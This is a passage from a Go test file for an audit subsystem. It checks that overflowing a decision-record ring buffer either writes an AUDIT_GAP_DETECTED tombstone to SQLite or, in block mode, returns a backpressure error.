		t.Fatalf("expected latency_histogram_ms.count >= 1, got %v", lat)
	}

	// 2) F12 Ring-buffer overflow under drop_warn emits AUDIT_GAP_DETECTED tombstone into SQLite.
	dbPath := filepath.Join(t.TempDir(), "f12_gap.db")
	store, err := audit.Open(dbPath)
	if err != nil {
		t.Fatalf("audit.Open: %v", err)
	}
	defer store.Close()

	metrics := audit.NewMetrics()
	rb := audit.NewRingBuffer(2, config.AuditOverflowDropWarn, store, metrics)
	for i := 0; i < 400; i++ {
		_ = rb.Enqueue(audit.DecisionRecord{
			SessionID: "sess_f12_flood",
			Action:    "ALLOW",
			RuleLayer: "L1_PRESET",
			RuleID:    "L1_PRESET",
		})
	}
	rb.Close()

	if metrics.AuditDroppedEvents() == 0 {
		t.Fatalf("expected audit_dropped_events > 0 under cap=2 flood")
	}
	recs, err := store.ListDecisions(context.Background(), "_system", 20)
	if err != nil {
		t.Fatalf("ListDecisions(_system): %v", err)
	}
	foundGap := false
	for _, rec := range recs {
		if rec.Action == "AUDIT_GAP_DETECTED" && rec.AuditGap != nil && rec.AuditGap.DroppedEvents > 0 {
			foundGap = true
			break
		}
	}
	if !foundGap {
		t.Fatalf("F12 violation: ring-buffer overflow dropped %d events without AUDIT_GAP_DETECTED tombstone!", metrics.AuditDroppedEvents())
	}

	// 3) F12 audit_overflow: block returns ErrAuditBackpressure when saturated.
	blockMetrics := audit.NewMetrics()
	blockRB := audit.NewRingBuffer(1, config.AuditOverflowBlock, store, blockMetrics)
	sawBackpressure := false
	for i := 0; i < 200; i++ {
		if err := blockRB.Enqueue(audit.DecisionRecord{
			SessionID: "sess_f12_blk",
			Action:    "ALLOW",
			RuleLayer: "L1_PRESET",
			RuleID:    "L1_PRESET",
		}); errors.Is(err, audit.ErrAuditBackpressure) {
			sawBackpressure = true
			break
		}
	}
	blockRB.Close()
	if !sawBackpressure {
		t.Fatalf("expected ErrAuditBackpressure under cap=1 audit_overflow=block flood")
	}
}
